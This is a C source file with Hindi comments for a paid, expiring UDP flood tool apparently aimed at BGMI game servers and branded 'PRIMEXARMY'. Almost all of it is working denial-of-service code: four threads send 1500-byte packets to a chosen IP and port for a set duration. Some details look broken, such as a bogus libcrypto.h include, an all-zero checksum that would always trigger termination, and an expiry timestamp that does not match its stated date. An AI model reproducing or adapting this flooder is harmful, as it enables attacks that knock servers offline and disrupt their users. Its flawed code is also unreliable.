#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <openssl/evp.h>
#include <libcrypto.h> 

// 'PRIMEXARMY' से संबंधित फ़ाइलों के लिए अनुमानित चेकसम
// NOTE: यह बाइनरी से मिला एक डमी चेकसम प्लेसहोल्डर है।
#define EXPECTED_SHA256_CHECKSUM "0000000000000000000000000000000000000000000000000000000000000000" 
// दिसंबर 1, 2025, 12:00:00 AM (UTC)
#define PROGRAM_EXPIRY_DATE 1764672000 

// फ़ंक्शन घोषणाएँ (Function Prototypes)
void print_modify_warning_and_terminate();
int check_sha256_integrity(const char *filename);
int check_expiry();
void *send_random_packets(void *arg);
void fill_bgmi_payload(void *payload, size_t len);

// वैश्विक संरचना (Global Struct) - थ्रेड डेटा पास करने के लिए
typedef struct {
    char ip[16];
    int port;
    int duration;
} thread_data_t;

// --- सुरक्षा और अखंडता जाँच (Security and Integrity Checks) ---

/*
 * यदि बाइनरी को संशोधित किया गया है तो चेतावनी प्रिंट करता है और बाहर निकल जाता है।
 */
void print_modify_warning_and_terminate() {
    // यहाँ अंतिम बदलाव है
    fprintf(stderr, "Buy new from PRIMEXARMY @PRIME_X_ARMY. Deleting you can't modify code by PRIMEXARMY @PRIME_X_ARMY\n");
    exit(EXIT_FAILURE);
}

/*
 * SHA-256 चेकसम की जाँच करता है।
 */
int check_sha256_integrity(const char *filename) {
    EVP_MD_CTX *mdctx = NULL;
    FILE *file = NULL;
    unsigned char hash[EVP_MAX_MD_SIZE];
    unsigned int hash_len;
    char calculated_checksum[EVP_MAX_MD_SIZE * 2 + 1];
    char buffer[1024];
    size_t bytes;

    if (!(mdctx = EVP_MD_CTX_new()) || EVP_DigestInit_ex(mdctx, EVP_sha256(), NULL) != 1) {
        fprintf(stderr, "EVP initialization failed\n");
        if (mdctx) EVP_MD_CTX_free(mdctx);
        return 0;
    }

    if (!(file = fopen(filename, "rb"))) {
        fprintf(stderr, "Failed to open binary for checksum\n");
        EVP_MD_CTX_free(mdctx);
        return 0;
    }

    while ((bytes = fread(buffer, 1, sizeof(buffer), file)) != 0) {
        if (EVP_DigestUpdate(mdctx, buffer, bytes) != 1) {
            fprintf(stderr, "EVP_DigestUpdate failed\n");
            fclose(file);
            EVP_MD_CTX_free(mdctx);
            return 0;
        }
    }
    fclose(file);

    if (EVP_DigestFinal_ex(mdctx, hash, &hash_len) != 1) {
        fprintf(stderr, "EVP_DigestFinal_ex failed\n");
        EVP_MD_CTX_free(mdctx);
        return 0;
    }
    EVP_MD_CTX_free(mdctx);

    // चेकसम को हेक्स स्ट्रिंग में बदलें
    for (int i = 0; i < hash_len; i++) {
        sprintf(calculated_checksum + i * 2, "%02x", hash[i]);
    }
    calculated_checksum[hash_len * 2] = '\0';

    // तुलना करें
    if (strcasecmp(calculated_checksum, EXPECTED_SHA256_CHECKSUM) != 0) {
        return 0; 
    }

    return 1; // सफल
}

/*
 * प्रोग्राम की समय सीमा (expiry) की जाँच करता है।
 */
int check_expiry() {
    time_t current_time = time(NULL);
    if (current_time > PROGRAM_EXPIRY_DATE) {
        puts("Program expired.");
        return 0; 
    }
    return 1; 
}

// --- पेलोड और नेटवर्क फ़ंक्शंस (Payload and Network Functions) ---

/*
 * BGMI से संबंधित पेलोड को भरता है।
 */
void fill_bgmi_payload(void *payload, size_t len) {
    memset(payload, 0x42, len); 
}

/*
 * एक अलग थ्रेड में पैकेट भेजने का कार्य (Worker Function)
 */
void *send_random_packets(void *arg) {
    thread_data_t *data = (thread_data_t *)arg;
    int sockfd;
    struct sockaddr_in servaddr;
    char payload[1500]; // UDP पैकेट के लिए सामान्य आकार
    time_t start_time = time(NULL);
    time_t current_time;

    // सॉकेट बनाएँ
    if ((sockfd = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {
        perror("Socket creation failed");
        pthread_exit(NULL);
    }

    memset(&servaddr, 0, sizeof(servaddr));
    servaddr.sin_family = AF_INET;
    servaddr.sin_port = htons(data->port);

    // IP पते को नंबर फॉर्मेट में बदलें
    if (inet_pton(AF_INET, data->ip, &servaddr.sin_addr) <= 0) {
        fprintf(stderr, "Invalid address\n");
        close(sockfd);
        pthread_exit(NULL);
    }

    fprintf(stderr, "Starting attack on %s:%d for %d seconds from thread %lu...\n",
            data->ip, data->port, data->duration, (unsigned long)pthread_self());

    // हमले का लूप
    do {
        fill_bgmi_payload(payload, sizeof(payload));

        if (sendto(sockfd, payload, sizeof(payload), 0,
                   (const struct sockaddr *)&servaddr, sizeof(servaddr)) < 0) {
            // Sendto failed
        }
        
        // एक छोटी देरी
        usleep(100); 

        current_time = time(NULL);
    } while (current_time < start_time + data->duration);

    close(sockfd);
    fprintf(stderr, "Thread %lu finished.\n", (unsigned long)pthread_self());
    pthread_exit(NULL);
}

// --- मुख्य फ़ंक्शन (Main Function) ---

int main(int argc, char *argv[]) {
    const char *program_name = argv[0];

    // 1. अखंडता जाँच (Integrity Check)
    if (!check_sha256_integrity(program_name)) {
        print_modify_warning_and_terminate();
        return EXIT_FAILURE;
    }
    
    // 2. समाप्ति जाँच (Expiry Check)
    if (!check_expiry()) {
        return EXIT_FAILURE;
    }

    // 3. उपयोग जाँच (Usage Check)
    if (argc != 4) {
        fprintf(stderr, "Usage: %s <IP> <port> <duration>\n", program_name);
        return EXIT_FAILURE;
    }

    // आर्गुमेंट पार्स करें
    const char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    
    // थ्रेड डेटा तैयार करें (Prepare Thread Data)
    thread_data_t thread_data;
    strncpy(thread_data.ip, ip, sizeof(thread_data.ip) - 1);
    thread_data.ip[sizeof(thread_data.ip) - 1] = '\0';
    thread_data.port = port;
    thread_data.duration = duration;

    // मल्टी-थ्रेडिंग सेटअप
    int num_threads = 4;
    pthread_t *threads = (pthread_t *)malloc(num_threads * sizeof(pthread_t));
    if (threads == NULL) {
        fprintf(stderr, "Malloc failed\n");
        return EXIT_FAILURE;
    }

    // थ्रेड बनाएँ
    for (int i = 0; i < num_threads; i++) {
        if (pthread_create(&threads[i], NULL, send_random_packets, &thread_data) != 0) {
            fprintf(stderr, "Thread creation failed\n");
            break; 
        }
    }

    // सभी थ्रेड्स के पूरा होने का इंतज़ार करें
    for (int i = 0; i < num_threads; i++) {
        pthread_join(threads[i], NULL);
    }

    free(threads);
    __cxa_finalize(NULL); 

    return 0;
}